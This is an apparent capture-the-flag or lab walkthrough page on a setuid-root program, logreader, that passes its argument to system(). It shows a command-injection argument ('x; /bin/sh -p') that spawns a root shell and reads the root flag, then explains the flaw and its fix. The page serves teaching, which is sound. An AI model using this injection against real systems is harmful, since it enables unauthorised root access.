# C01 · Station D — argument into a shell · ★★☆☆

> [[Chapter-01-Overview]] · Previous: [[C01-Station-C-PATH-Hijack]] · Next: [[C01-Station-E-Shared-Object-Hijack]]
> Host: `target-suid` · binary: `/usr/local/bin/logreader`

`logreader` pastes your argument into a shell command, and the binary is setuid root.

## Spot it

```bash
ls -l /usr/local/bin/logreader
/usr/local/bin/logreader
strings /usr/local/bin/logreader | grep system
```

Usage wants a logfile name. `strings` shows a command built around your argument.

## Do it

```bash
/usr/local/bin/logreader 'x; /bin/sh -p'
id
cat /root/flag.txt
```

The `x` is the dummy filename. The semicolon starts a second command. `-p` keeps root.

## Why

The program builds a string and passes it to `system()`, which runs `/bin/sh -c`. The shell treats `;` as "run the next command." The setuid bit makes that shell root.

## Fix

Do not pass user input to a shell. Open the file in the program. `chmod 755` removes the setuid bit.
